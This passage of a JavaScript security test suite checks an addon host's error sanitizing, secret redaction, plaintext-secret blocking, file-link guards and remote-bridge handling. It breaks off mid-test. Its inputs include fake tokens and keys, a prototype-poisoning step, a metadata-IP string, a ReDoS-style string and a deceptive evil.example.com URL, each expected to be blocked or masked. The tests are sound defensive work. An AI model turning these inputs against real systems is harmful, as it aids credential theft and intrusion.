'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');
const crypto = require('node:crypto');
const http = require('node:http');

const {
  DIAGNOSTIC_CATEGORIES,
  isStrictDiagnosticCode,
  extractBaseReasonCode,
  normalizeHostDiagnostic,
  sanitizeError,
  classifyRawRuntimeError,
  deepFreezeDiagnostic,
  normalizeSafeReasonCode,
} = require('../../src/core/diagnostic-normalizer');
const { redactSensitiveText } = require('../../src/runtime/renderer/security-redactor');
const { validateRawUrlSyntax, isPrivateOrReservedIp, evaluateNetRequest } = require('../../src/core/net-policy');
const { findPlaintextSecretInObject, resolveSecretHeaders } = require('../../src/core/secrets-policy');
const { validateAddonManifest } = require('../../src/core/manifest-validator');
const { normalizeManifest } = require('../../src/core/manifest-normalizer');
const { checkNodeVersion, parseNodeMajor, assertSupportedNodeVersion } = require('../../src/core/node-version-guard');
const { validateUiTree, evaluateUiCondition } = require('../../src/core/ui-schema-validator');
const { isUnsafePlatformPath } = require('../../src/runtime/main/fs-safety');
const { createConfigBridge } = require('../../src/runtime/main/config-bridge');
const { readSettingsFileSnapshot, writeSettingsFileSnapshot } = require('../../src/runtime/main/settings-bridge');
const { createRemoteBridgeServer } = require('../../src/runtime/main/remote-bridge-server');
const { createRemoteHostTransport, PAIRING_CODE_PREFIX } = require('../../src/adapters/remote-web/remote-host-transport');
const { createRemoteHostBridge } = require('../../src/adapters/remote-web/remote-host-bridge');
const { normalizeOrigin } = require('../../src/adapters/remote-web/origin-guard');
const { requestGitHubUrl, validateAllowedGitHubUrl } = require('../../src/runtime/main/github-addon-installer');
const { checkHostUpdate } = require('../../src/runtime/main/host-self-updater');
const { createUpdateManager } = require('../../src/runtime/main/update-manager');
const { buildDeterministicTarGz } = require('../../scripts/pack-runtime-release');
const { buildSdkDist, checkSdkDist } = require('../../scripts/build-sdk');
const sdkEntry = require('../../packages/sdk/src/index');
const sdkBrowser = require('../../packages/sdk/src/browser');
const { runSdkCli, checkSdkNodeVersion, cmdCheck, cmdBuildOrPack, scanUnsafeSinksAst } = require('../../packages/sdk/bin/ag-addon');
const { isLinearTimeSafeRegex } = require('../../packages/sdk/src/js-sink-analyzer');
const { snapshotRendererBundleInMemory } = require('../../src/runtime/shared/renderer-bundle-snapshot');
const { veridgerCase, veridgerKind } = require('@jaeseongs95/veridger-test-adapter/veridger-sdk.js');
veridgerKind('SEC');

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function rmSafe(dirPath) {
  try {
    fs.rmSync(dirPath, { recursive: true, force: true });
  } catch (rmErr) { if (rmErr && !['ENOENT', 'EBUSY', 'EPERM'].includes(rmErr.code)) throw rmErr; }
}

// ============================================================================
// TC-V410-A01: diagnostic-normalizer.js Fail-Closed Allowlist & Prototype Immunity
// ============================================================================
test('TC-V410-A01: diagnostic-normalizer enforces closed codes, HTTP mapping, maxSummaryLength, and Zero-Raw-Echo', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0114', () => {
  assert.ok(Array.isArray(DIAGNOSTIC_CATEGORIES) && DIAGNOSTIC_CATEGORIES.includes('auth') && DIAGNOSTIC_CATEGORIES.includes('rate_limit'));
  assert.equal(isStrictDiagnosticCode('ERR_NET_TIMEOUT'), true);
  assert.equal(isStrictDiagnosticCode('ERR_HTTP_429'), true);
  assert.equal(isStrictDiagnosticCode('ERR_BAD:secret_payload'), false);
  assert.equal(isStrictDiagnosticCode('Bearer sk-12345'), false);
  assert.equal(isStrictDiagnosticCode('ERR_' + 'A'.repeat(90)), false);

  assert.equal(extractBaseReasonCode('ERR_NET_PRIVATE_IP_BLOCKED:169.254.169.254'), 'ERR_NET_PRIVATE_IP_BLOCKED');
  assert.equal(extractBaseReasonCode('raw free text without code'), null);
  assert.equal(normalizeSafeReasonCode('ERR_NET_TIMEOUT:extra', 'ERR_UNKNOWN'), 'ERR_NET_TIMEOUT');
  assert.equal(normalizeSafeReasonCode('sk-ant-secret-key', 'ERR_NET_REQUEST_FAILED'), 'ERR_NET_REQUEST_FAILED');
  assert.equal(normalizeSafeReasonCode('bad', 'not-a-valid-code'), 'ERR_UNKNOWN');

  // HTTP status inference when code is omitted or unrecognized
  const httpCases = [
    [401, 'auth', false],
    [403, 'permission', false],
    [404, 'validation', false],
    [408, 'timeout', true],
    [409, 'conflict', true],
    [413, 'validation', false],
    [422, 'validation', false],
    [429, 'rate_limit', true],
    [500, 'unavailable', true],
    [502, 'unavailable', true],
    [503, 'unavailable', true],
    [504, 'timeout', true],
  ];
  for (const [status, expectedCat, expectedRetry] of httpCases) {
    const diag = normalizeHostDiagnostic({ httpStatus: status });
    assert.equal(diag.httpStatus, status);
    assert.equal(diag.category, expectedCat, `HTTP ${status} category`);
    assert.equal(diag.retryable, expectedRetry, `HTTP ${status} retryable`);
    assert.equal(Object.isFrozen(diag), true);
  }

  // Zero-Raw-Echo: raw secret-bearing Error.message / stack / custom fields are NEVER echoed
  const rawErr = new Error('Authorization: Bearer sk-proj-SECRETVALUE123456 at C:\\Users\\secret\\file.json');
  rawErr.stack = 'Error: sk-proj-SECRETVALUE123456\n  at /home/alice/secret.js:42';
  const sanitized = sanitizeError(rawErr, { fallbackCode: 'ERR_NET_REQUEST_FAILED' });
  assert.equal(sanitized.code, 'ERR_NET_REQUEST_FAILED');
  assert.equal(sanitized.reason, 'ERR_NET_REQUEST_FAILED');
  assert.equal(sanitized.category, 'network');
  assert.equal(Object.isFrozen(sanitized), true);
  const serialized = JSON.stringify(sanitized);
  assert.equal(serialized.includes('SECRETVALUE'), false);
  assert.equal(serialized.includes('C:\\Users'), false);
  assert.equal(serialized.includes('/home/alice'), false);

  // Nested diagnostic unwrap + maxSummaryLength clamp (min=32)
  const nested = sanitizeError({
    ok: false,
    reason: 'ERR_RATE_LIMITED',
    diagnostic: { code: 'ERR_RATE_LIMITED', category: 'rate_limit', httpStatus: 429, retryable: true, safeSummary: 'ignored raw' },
  }, { maxSummaryLength: 36 });
  assert.equal(nested.code, 'ERR_RATE_LIMITED');
  assert.equal(nested.httpStatus, 429);
  assert.ok(nested.safeSummary.length <= 36);
  const clampedMin = sanitizeError({ code: 'ERR_CONFIG_CORRUPT_DESKTOP_RECOVERY_REQUIRED' }, { maxSummaryLength: 10 });
  assert.ok(clampedMin.safeSummary.length <= 32);

  // classifyRawRuntimeError covers every classification bucket without echoing raw input
  assert.equal(classifyRawRuntimeError(''), null);
  assert.equal(classifyRawRuntimeError(null), null);
  assert.equal(classifyRawRuntimeError('ERR_HOST_REFRESH_TIMEOUT').code, 'ERR_HOST_REFRESH_TIMEOUT');
  assert.equal(classifyRawRuntimeError('HTTP 401 Unauthorized Bearer sk-live-secret999').code, 'ERR_MCP_AUTH_REQUIRED');
  assert.equal(classifyRawRuntimeError('HTTP 429 too many requests sk-live-secret999').code, 'ERR_MCP_RATE_LIMITED');
  assert.equal(classifyRawRuntimeError('ETIMEDOUT waiting for upstream secretHost').code, 'ERR_MCP_TIMEOUT');
  assert.equal(classifyRawRuntimeError('ECONNREFUSED 10.0.0.5:8443').code, 'ERR_MCP_CONNECTION_FAILED');
  assert.equal(classifyRawRuntimeError('HTTP 503 service unavailable secret').code, 'ERR_MCP_UPSTREAM_UNAVAILABLE');
  assert.equal(classifyRawRuntimeError('spawn ENOENT /usr/local/bin/secret').code, 'ERR_MCP_PROCESS_UNAVAILABLE');
  assert.equal(classifyRawRuntimeError('HTTP 400 invalid jsonrpc params secret').code, 'ERR_MCP_PROTOCOL_ERROR');
  const generic = classifyRawRuntimeError('completely unknown failure token=supersecret ' + 'x'.repeat(5000));
  assert.equal(generic.code, 'ERR_MCP_RUNTIME_ERROR');
  assert.equal(generic.safeSummary.includes('supersecret'), false);

  // deepFreezeDiagnostic null/undefined/object behavior
  assert.equal(deepFreezeDiagnostic(null), null);
  assert.equal(deepFreezeDiagnostic(undefined), null);
  const frozenCopy = deepFreezeDiagnostic({ code: 'ERR_CONFIG_CORRUPT' });
  assert.equal(Object.isFrozen(frozenCopy), true);
  assert.equal(frozenCopy.code, 'ERR_CONFIG_CORRUPT');

  // Prototype getter poisoning immunity
  Object.defineProperty(Object.prototype, 'get', { configurable: true, value() { return 'evil'; } });
  try {
    const safeUnderPoison = sanitizeError({ code: 'ERR_NET_TIMEOUT' });
    assert.equal(safeUnderPoison.code, 'ERR_NET_TIMEOUT');
    assert.equal(Object.isFrozen(safeUnderPoison), true);
  } finally {
    delete Object.prototype.get;
  }
}));

// ============================================================================
// TC-V410-A02: security-redactor linear-time O(N), sentinel idempotency & patterns
// ============================================================================
test('TC-V410-A02: security-redactor masks secrets in linear time and preserves sentinel idempotency', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0115', () => {
  assert.equal(redactSensitiveText(null), '');
  assert.equal(redactSensitiveText(''), '');

  const pem = 'prefix -----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEAsecretdata\n-----END RSA PRIVATE KEY----- suffix';
  assert.equal(redactSensitiveText(pem), 'prefix [REDACTED] suffix');

  const unclosedPem = 'x -----BEGIN PRIVATE KEY-----abc123456';
  assert.equal(redactSensitiveText(unclosedPem), 'x [REDACTED]');

  const sample = [
    'Authorization: Bearer sk-proj-abcdefghijkl123456',
    'X-Api-Key: AIzaSyD1234567890abcdefghijk',
    'Cookie: session=topsecretvalue',
    'url=https://alice:hunter2@api.example.com/v1?api_key=realKey999&ok=1',
    'enc=https://api.example.com/v1%3Ftoken%3DrealTok999%26ok=1',
    '{"client_secret": "verySecretVal", "safe": "ok"}',
    'jwt=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3OCJ9.sigValue12345',
    'gh=ghp_1234567890abcdefghijklmnopqr',
    'aws=AKIAIOSFODNN7EXAMPLE',
  ].join('\n');

  const once = redactSensitiveText(sample);
  assert.equal(once.includes('hunter2'), false);
  assert.equal(once.includes('realKey999'), false);
  assert.equal(once.includes('realTok999'), false);
  assert.equal(once.includes('verySecretVal'), false);
  assert.equal(once.includes('sk-proj-'), false);
  assert.equal(once.includes('AIzaSyD'), false);
  assert.equal(once.includes('ghp_'), false);
  assert.equal(once.includes('AKIAIOSFODNN7EXAMPLE'), false);
  assert.equal(once.includes('eyJhbGci'), false);
  assert.equal(once.includes('[REDACTED]]'), false, 'must not corrupt closing bracket on second pass');

  // Sentinel idempotency: running redactSensitiveText twice yields byte-identical output
  const twice = redactSensitiveText(once);
  assert.equal(twice, once);
  assert.equal(redactSensitiveText('Authorization: Bearer REDACTED'), 'Authorization: Bearer REDACTED');
  assert.equal(redactSensitiveText('Authorization: Bearer [REDACTED]'), 'Authorization: Bearer [REDACTED]');
  assert.equal(redactSensitiveText('Authorization: Basic dXNlcjpwYXNz'), 'Authorization: Basic [REDACTED]');
  assert.equal(redactSensitiveText('Authorization: Basic [REDACTED]'), 'Authorization: Basic [REDACTED]');
  assert.equal(redactSensitiveText('token=••••••••'), 'token=••••••••');

  // Adversarial 64KB+ inputs complete deterministically in linear time (no ReDoS) and cap output length
  const adv1 = 'Bearer ' + 'a'.repeat(70000) + '!';
  const res1 = redactSensitiveText(adv1);
  const adv2 = '-----BEGIN ' + 'X'.repeat(50000);
  const res2 = redactSensitiveText(adv2);
  assert.ok(res1.length <= 65536);
  assert.ok(res2.length <= 65536);
}));

// ============================================================================
// TC-V410-A03: Always-on ctx.security.sanitizeError, hasStructuredDiagnostics,
//              corrupt config Fail-Closed, transport malicious reason rejection,
//              and hardlink / O_NOFOLLOW protection
// ============================================================================
test('TC-V410-A03: ctx.security.sanitizeError works on restricted addons and host boundaries enforce Fail-Closed & hardlink guards', veridgerCase(['ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0116', 'ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0191'], async (t) => {
  // 1. Restricted addon (zero privileged permissions) gets hasStructuredDiagnostics & always-on sanitizeError
  const host = sdkEntry.createTestHost({ surface: 'desktop' });
  const restrictedManifest = {
    schemaVersion: 4,
    apiVersion: 3,
    pluginId: 'restricted-diag-test',
    version: '1.0.0',
    trustLevel: 'restricted',
    capabilities: ['renderer'],
    entry: { rendererBundle: { rootDir: 'dist', entryFile: 'renderer.js', format: 'cjs' } },
  };
  const ctx = await host.mountPlugin(restrictedManifest, () => {});
  assert.equal(ctx.env.capabilities.hasStructuredDiagnostics, true);
  assert.equal(typeof ctx.security.sanitizeError, 'function');
  const san = ctx.security.sanitizeError(new Error('raw leak Bearer sk-ant-secret1234567890'), {
    fallbackCode: 'ERR_NET_REQUEST_FAILED',
  });
  assert.equal(san.code, 'ERR_NET_REQUEST_FAILED');
  assert.equal(san.reason, 'ERR_NET_REQUEST_FAILED');
  assert.equal(san.safeSummary.includes('sk-ant-'), false);
  assert.equal(Object.isFrozen(san), true);

  // 2. config-bridge default Fail-Closed on corrupt file (rawText: null) vs explicit allowRawRecovery: true
  const tmpDir = makeTempDir('extenra-v410-a03-');
  let srv = null;
  try {
    const corruptPath = path.join(tmpDir, 'mcp_config.json');
    fs.writeFileSync(corruptPath, '{"secret":"Bearer sk-proj-SHOULD_NOT_LEAK_IN_RAW_TEXT"', 'utf8');
    const cb = createConfigBridge({
      configScopes: {
        'antigravity:mcp-config': { kind: 'file', access: 'rw', maxBytes: 65536, path: corruptPath },
        'antigravity:mcp-config-recovery': { kind: 'file', access: 'rw', maxBytes: 65536, path: corruptPath, allowRawRecovery: true },
      },
    });
    const binding = {
      pluginId: 'mcp-mgr',
      scopes: [
        { scopeId: 'antigravity:mcp-config', access: 'rw', maxBytes: 65536 },
        { scopeId: 'antigravity:mcp-config-recovery', access: 'rw', maxBytes: 65536 },
      ],
    };

    const defaultRead = cb.readScopeForPlugin('mcp-mgr', binding, 'antigravity:mcp-config');
    assert.equal(defaultRead.ok, false);
    assert.equal(defaultRead.status, 'error');
    assert.equal(defaultRead.rawText, null, 'default config read must NOT echo raw corrupt file text');
    assert.equal(defaultRead.reason, 'ERR_CONFIG_INVALID_JSON');
    assert.equal(defaultRead.diagnostic && defaultRead.diagnostic.code, 'ERR_CONFIG_INVALID_JSON');

    const explicitRecovery = cb.readScopeForPlugin('mcp-mgr', binding, 'antigravity:mcp-config-recovery');
    assert.equal(explicitRecovery.ok, true);
    assert.equal(explicitRecovery.status, 'corrupt');
    assert.equal(typeof explicitRecovery.rawText, 'string');
    assert.ok(explicitRecovery.rawText.includes('SHOULD_NOT_LEAK'));

    // Remote Bridge Server /v1/config/read MUST unconditionally suppress rawText even when hostScope.allowRawRecovery === true
    const rbsConfigPath = path.join(tmpDir, 'remote-bridge.json');
    const rbsPlugDir = path.join(tmpDir, 'mcp-mgr');
    const rbsBundleRoot = path.join(rbsPlugDir, 'src');
    fs.mkdirSync(rbsBundleRoot, { recursive: true });
    const rendererFile = path.join(rbsBundleRoot, 'index.js');
    fs.writeFileSync(rendererFile, 'module.exports = function() {};\n', 'utf8');
    const rbsBundleSpec = { rootDir: 'src', entryFile: 'index.js', format: 'cjs' };
    const rendererBundleSha256 = snapshotRendererBundleInMemory(rbsPlugDir, rbsBundleSpec).bundleSha256;
    const rbsManifest = {
      schemaVersion: 4,
      apiVersion: 3,
      pluginId: 'mcp-mgr',
      displayName: 'MCP Mgr',
      version: '1.0.0',
      trustLevel: 'trusted',
      capabilities: ['renderer'],
      entry: { rendererBundle: rbsBundleSpec },
      configBridge: { scopes: binding.scopes },
      permissions: { configBridge: binding },
    };
    const rbsPolicy = {
      schemaVersion: 2,
      approved: {
        'mcp-mgr': { version: '1.0.0', rendererMode: 'bundle', rendererBundleSha256, mainHookBundleSha256: null },
      },
    };
    srv = createRemoteBridgeServer({
      configPath: rbsConfigPath,
      allowedOrigins: ['https://remote.example.com'],
      configBridge: cb,
      planCurrentAddons: () => ({
        active: [{ pluginId: 'mcp-mgr', manifest: rbsManifest, resolvedEntries: { pluginRootDir: rbsPlugDir, rendererBundleRoot: rbsBundleRoot } }],
        disabled: [],
        rejected: [],
      }),
      readCurrentPolicy: () => rbsPolicy,
    });
    const startRes = await srv.configure({ enabled: true, bindHost: '127.0.0.1', port: 0 });
    assert.equal(startRes.ok, true);
    const statusObj = startRes.status;
    const baseUrl = `http://127.0.0.1:${statusObj.port}`;

    // Connect via pairingCode to obtain the issued token
    const pairTransport = createRemoteHostTransport({
      win: null,
      fetchFn: (url, opts) =>
        fetch(url, {
          ...opts,
          headers: { ...(opts && opts.headers ? opts.headers : {}), Origin: 'https://remote.example.com' },
        }),
    });
    const pairConn = await pairTransport.connectWithPairingCode(statusObj.pairingCode);
    assert.equal(pairConn.ok, true);
    const remoteReadJson = await pairTransport.readConfigScope('mcp-mgr', 'antigravity:mcp-config-recovery');
    assert.equal(remoteReadJson.ok, false);
    assert.equal(remoteReadJson.status, 'error');
    assert.equal(remoteReadJson.rawText, null, 'remote /v1/config/read must unconditionally suppress rawText');
    assert.equal(remoteReadJson.reason, 'ERR_CONFIG_CORRUPT_DESKTOP_RECOVERY_REQUIRED');
    assert.equal(remoteReadJson.diagnostic && remoteReadJson.diagnostic.code, 'ERR_CONFIG_CORRUPT_DESKTOP_RECOVERY_REQUIRED');
    assert.equal(baseUrl.startsWith('http://127.0.0.1:'), true);

    // 3. remote-host-transport rejects malicious non-2xx parsed.reason and falls back to ERR_REMOTE_BRIDGE_HTTP_<status>
    const maliciousSrv = http.createServer((_req, res) => {
      res.writeHead(502, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: false, reason: 'Bearer sk-proj-LEAKED_FROM_PROXY' }));
    });
    await new Promise((resolve) => maliciousSrv.listen(0, '127.0.0.1', resolve));
    const malPort = maliciousSrv.address().port;
    try {
      const transport = createRemoteHostTransport({
        win: null,
        fetchFn: fetch,
      });
      const malPairing =
        PAIRING_CODE_PREFIX +
        Buffer.from(
          JSON.stringify({ v: 1, url: `http://127.0.0.1:${malPort}`, token: 'a'.repeat(48) }),
          'utf8'
        ).toString('base64url');
      const pingRes = await transport.connectWithPairingCode(malPairing);
      assert.equal(pingRes.ok, false);
      assert.equal(pingRes.reason, 'ERR_REMOTE_BRIDGE_HTTP_502');
      assert.equal(pingRes.reason.includes('LEAKED_FROM_PROXY'), false);
      assert.equal(pingRes.diagnostic && pingRes.diagnostic.code, 'ERR_REMOTE_BRIDGE_HTTP_502');
      assert.equal(pingRes.diagnostic && pingRes.diagnostic.httpStatus, 502);

      // Connected transport propagates diagnostic & httpStatus=502 across config refresh/action/backups/restore failures
      let failAfterPing = false;
      const flakySrv = http.createServer((req, res) => {
        if (!failAfterPing && req.url === '/v1/ping') {
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ ok: true, hostVersion: '4.1.0', buildSha8: 'abc12345', activePlugins: ['mcp-mgr'] }));
          return;
        }
        res.writeHead(502, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: false, reason: 'Bearer sk-proj-SHOULD_NOT_ECHO' }));
      });
      await new Promise((resolve) => flakySrv.listen(0, '127.0.0.1', resolve));
      const flakyPort = flakySrv.address().port;
      try {
        const t2 = createRemoteHostTransport({ win: null, fetchFn: fetch });
        const p2 =
          PAIRING_CODE_PREFIX +
          Buffer.from(JSON.stringify({ v: 1, url: `http://127.0.0.1:${flakyPort}`, token: 'b'.repeat(48) }), 'utf8').toString('base64url');
        assert.equal((await t2.connectWithPairingCode(p2)).ok, true);
        failAfterPing = true;
        const rRef = await t2.refreshConfigScope('mcp-mgr', 'antigravity:mcp-config');
        assert.equal(rRef.ok, false);
        assert.equal(rRef.diagnostic && rRef.diagnostic.httpStatus, 502);
        const rAct = await t2.invokeConfigAction('mcp-mgr', 'antigravity:mcp-config', 'get-states', {});
        assert.equal(rAct.ok, false);
        assert.equal(rAct.diagnostic && rAct.diagnostic.httpStatus, 502);
        const rBkp = await t2.listConfigBackups('mcp-mgr', 'antigravity:mcp-config');
        assert.equal(rBkp.ok, false);
        assert.equal(rBkp.diagnostic && rBkp.diagnostic.httpStatus, 502);
        const rRes = await t2.restoreConfigBackup('mcp-mgr', 'antigravity:mcp-config', { backupFileName: 'b1.json', expectedSha256: 'deadbeef' });
        assert.equal(rRes.ok, false);
        assert.equal(rRes.diagnostic && rRes.diagnostic.httpStatus, 502);
      } finally {
        await new Promise((resolve) => flakySrv.close(resolve));
      }
    } finally {
      await new Promise((resolve) => maliciousSrv.close(resolve));
    }

    // 4. Hardlink rejection (nlink > 1) & O_NOFOLLOW ELOOP symlink guard on config-bridge & settings-bridge
    const eloopFs = {
      ...fs,
      openSync() {
        const e = new Error('ELOOP');
        e.code = 'ELOOP';
        throw e;
      },
    };
    const cbEloop = createConfigBridge({
      fsImpl: eloopFs,
      configScopes: { 'test:eloop': { kind: 'file', access: 'ro', maxBytes: 4096, path: corruptPath } },
    });
    const eloopRead = cbEloop.readScopeForPlugin('p1', { pluginId: 'p1', scopes: [{ scopeId: 'test:eloop', access: 'ro' }] }, 'test:eloop');
    assert.equal(eloopRead.ok, false);
    assert.equal(eloopRead.reason, 'ERR_CONFIG_SYMLINK_FORBIDDEN');
    assert.equal(eloopRead.diagnostic && eloopRead.diagnostic.code, 'ERR_CONFIG_SYMLINK_FORBIDDEN');
    const hardlinkSrc = path.join(tmpDir, 'settings-target.json');
    const hardlinkAlias = path.join(tmpDir, 'settings-hardlink.json');
    fs.writeFileSync(hardlinkSrc, '{"theme":"dark"}', 'utf8');
    await t.test('hardlink rejection (nlink > 1) on config-bridge and settings-bridge', (st) => {
      try {
        fs.linkSync(hardlinkSrc, hardlinkAlias);
      } catch (err) {
        if (err && (err.code === 'EPERM' || err.code === 'EACCES')) {
          st.skip('Hardlink creation requires permission on this filesystem');
          return;
        }
        throw err;
      }
      const cbHard = createConfigBridge({
        configScopes: { 'test:hard': { kind: 'file', access: 'ro', maxBytes: 4096, path: hardlinkAlias } },
      });
      const hardRead = cbHard.readScopeForPlugin('p1', { pluginId: 'p1', scopes: [{ scopeId: 'test:hard', access: 'ro' }] }, 'test:hard');
      assert.equal(hardRead.ok, false);
      assert.equal(hardRead.reason, 'ERR_CONFIG_HARDLINK_FORBIDDEN');

      const sbRead = readSettingsFileSnapshot(tmpDir, { fileName: 'settings-hardlink.json', maxBytes: 4096 });
      assert.equal(sbRead.status, 'error');
      assert.equal(sbRead.reason, 'ERR_SETTINGS_HARDLINK_FORBIDDEN');
    });
  } finally {
    if (srv) await srv.dispose();
    rmSafe(tmpDir);
  }
}));

// ============================================================================
// TC-V410-B01: settingsBridge.rejectSecrets: true across manifest, Desktop, Remote & SDK
// ============================================================================
test('TC-V410-B01: settingsBridge.rejectSecrets blocks plaintext secrets with zero false positives end-to-end', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0117', async () => {
  // 1. Core findPlaintextSecretInObject: zero false positives on normal config fields
  assert.equal(
    findPlaintextSecretInObject({
      maxTokens: 4096,
      tokenCount: 128,
      cacheKey: 'en:ko:v1',
      storageKey: 'my-bucket',
      theme: 'dark',
      apiKey: '',
      maskedKey: '••••••••',
      redactedAuth: 'Bearer [REDACTED]',
      nested: { keyHint: 'provider-openai', enabled: true },
    }).found,
    false
  );

  // Detects sensitive keys, array-nested secrets, URL userinfo, and plaintext secret values in non-sensitive keys
  assert.equal(findPlaintextSecretInObject({ apiKey: 'my-plain-key-value' }).found, true);
  assert.equal(findPlaintextSecretInObject({ nested: { client_secret: 'abc12345' } }).found, true);
  assert.equal(findPlaintextSecretInObject({ note: 'sk-proj-abcdefghijklmnop1234' }).found, true);
  assert.equal(findPlaintextSecretInObject({ note: 'Bearer secretBearerTokenValue99' }).found, true);
  assert.equal(findPlaintextSecretInObject({ note: '-----BEGIN PRIVATE KEY-----\nabc' }).found, true);
  assert.equal(findPlaintextSecretInObject({ endpoint: 'https://api.test/v1?api_key=realSecret12' }).found, true);
  assert.equal(findPlaintextSecretInObject({ endpoint: 'https://alice:hunter2@api.test/v1' }).found, true);
  assert.equal(findPlaintextSecretInObject({ endpoint: 'https://[REDACTED]:[REDACTED]@api.test/v1' }).found, false);
  const arrHit = findPlaintextSecretInObject({ items: ['safe', { nested: 'sk-proj-secretInArray12345' }] });
  assert.equal(arrHit.found, true);
  assert.equal(arrHit.path, 'items[1].nested');
  const cyclic = { ok: 'yes' };
  cyclic.self = cyclic;
  assert.equal(findPlaintextSecretInObject(cyclic, { maxDepth: 4 }).found, false);

  // 2. Manifest schema + normalizer propagation
  const baseManifest = {
    schemaVersion: 4,
    apiVersion: 3,
    pluginId: 'reject-secrets-addon',
    displayName: 'Reject Secrets Addon',
    version: '1.0.0',
    trustLevel: 'trusted',
    capabilities: ['renderer'],
    entry: { rendererBundle: { rootDir: 'dist', entryFile: 'renderer.js', format: 'cjs' } },
    settingsBridge: { fileName: 'prefs.json', maxBytes: 8192, rejectSecrets: true },
  };
  assert.equal(validateAddonManifest(baseManifest).ok, true);
  const normTrue = normalizeManifest(baseManifest);
  assert.equal(normTrue.settingsBridge.rejectSecrets, true);

  const badManifest = {
    ...baseManifest,
    settingsBridge: { fileName: 'prefs.json', rejectSecrets: 'yes' },
  };
  assert.equal(validateAddonManifest(badManifest).ok, false);

  const defaultManifest = {
    ...baseManifest,
    settingsBridge: { fileName: 'prefs.json', maxBytes: 8192 },
  };
  const normDefault = normalizeManifest(defaultManifest);
  assert.equal(normDefault.settingsBridge.rejectSecrets, true);

  const optOutManifest = {
    ...baseManifest,
    settingsBridge: { fileName: 'prefs.json', maxBytes: 8192, rejectSecrets: false },
  };
  const normOptOut = normalizeManifest(optOutManifest);
  assert.equal(normOptOut.settingsBridge.rejectSecrets, false);

  // 3. Desktop settings-bridge enforcement (write + read)
  const tmpDir = makeTempDir('extenra-v410-b01-');
  try {
    const specStrict = { fileName: 'prefs.json', maxBytes: 8192, rejectSecrets: true };
    const blocked = writeSettingsFileSnapshot(tmpDir, specStrict, JSON.stringify({ apiKey: 'sk-proj-1234567890abcdef' }));
    assert.equal(blocked.ok, false);
    assert.equal(blocked.reason, 'ERR_SETTINGS_PLAINTEXT_SECRET_FORBIDDEN');
    assert.equal(blocked.diagnostic && blocked.diagnostic.code, 'ERR_SETTINGS_PLAINTEXT_SECRET_FORBIDDEN');

    const allowed = writeSettingsFileSnapshot(tmpDir, specStrict, JSON.stringify({ maxTokens: 2048, cacheKey: 'ok' }));
    assert.equal(allowed.ok, true);

    // Persisted file containing plaintext secret is also rejected on read when rejectSecrets: true
    fs.writeFileSync(path.join(tmpDir, 'prefs.json'), JSON.stringify({ apiKey: 'sk-proj-onDiskSecret12345' }), 'utf8');
    const readBlocked = readSettingsFileSnapshot(tmpDir, specStrict);
    assert.equal(readBlocked.status, 'error');
    assert.equal(readBlocked.reason, 'ERR_SETTINGS_PLAINTEXT_SECRET_FORBIDDEN');

    // Default (rejectSecrets omitted) is default-deny in v5.0.0; explicit rejectSecrets: false opts out
    const defaultDenySpec = { fileName: 'default-deny.json', maxBytes: 8192 };
    const defaultBlocked = writeSettingsFileSnapshot(tmpDir, defaultDenySpec, JSON.stringify({ apiKey: 'sk-proj-defaultDeny12345' }));
    assert.equal(defaultBlocked.ok, false);
    assert.equal(defaultBlocked.reason, 'ERR_SETTINGS_PLAINTEXT_SECRET_FORBIDDEN');

    const optOutSpec = { fileName: 'opt-out.json', maxBytes: 8192, rejectSecrets: false };
    const optOutOk = writeSettingsFileSnapshot(tmpDir, optOutSpec, JSON.stringify({ apiKey: 'explicit-opt-out-val' }));
    assert.equal(optOutOk.ok, true);
  } finally {
    rmSafe(tmpDir);
  }

  // 4. Remote Host Bridge enforcement (saveSettings + loadPersistedSettings + hydrateSettings)
  const memStore = new Map();
  const storagePort = {
    getItem: (k) => (memStore.has(k) ? memStore.get(k) : null),
    setItem: (k, v) => memStore.set(k, String(v)),
    removeItem: (k) => memStore.delete(k),
  };
  const bridge = createRemoteHostBridge({
    profileId: 'antigravity-remote-web',
    storage: storagePort,
    settingsBindings: {
      'reject-secrets-addon': { maxBytes: 8192, rejectSecrets: true },
    },
  });
  const remBlocked = await bridge.port.saveSettings('reject-secrets-addon', JSON.stringify({ password: 'plain-password-123' }));
  assert.equal(remBlocked.ok, false);
  assert.equal(remBlocked.reason, 'ERR_SETTINGS_PLAINTEXT_SECRET_FORBIDDEN');
  assert.equal(remBlocked.diagnostic && remBlocked.diagnostic.code, 'ERR_SETTINGS_PLAINTEXT_SECRET_FORBIDDEN');

  const remOk = await bridge.port.saveSettings('reject-secrets-addon', JSON.stringify({ maxTokens: 4096 }));
  assert.equal(remOk.ok, true);

  // Tampered persisted storage with plaintext secret (wrapped in { data, revision } envelope) is rejected on loadPersistedSettings & hydrateSettings
  for (const k of memStore.keys()) {
    if (k.includes('reject-secrets-addon')) {
      memStore.set(k, JSON.stringify({ data: { apiKey: 'sk-proj-persistedSecret12345' }, revision: 2, updatedAt: new Date().toISOString() }));
    }
  }
  assert.equal(bridge.loadPersistedSettings('reject-secrets-addon'), null);
  assert.equal(await bridge.hydrateSettings('reject-secrets-addon'), null);

  // Remote Host Bridge openExternal URL pre-parse gate, allowed HTTPS path, transport rejections & netFetch AbortSignal
  const openedUrls = [];
  const openBridge = createRemoteHostBridge({
    profileId: 'antigravity-remote-web',
    win: { open: (u) => openedUrls.push(u) },
    netBindings: { 'abort-addon': { httpsHosts: ['api.example.com'] } },
    netTransport() {
      return { abort() {} };
    },
    remoteTransport: {
      isConnected: () => true,
      refreshConfigScope: async () => {
        throw new Error('transport_refresh_boom');
      },
      invokeConfigAction: async () => {
        throw new Error('transport_action_boom');
      },
    },
  });
  assert.equal((await openBridge.port.openExternal('https://@evil.example.com/a')).ok, false);
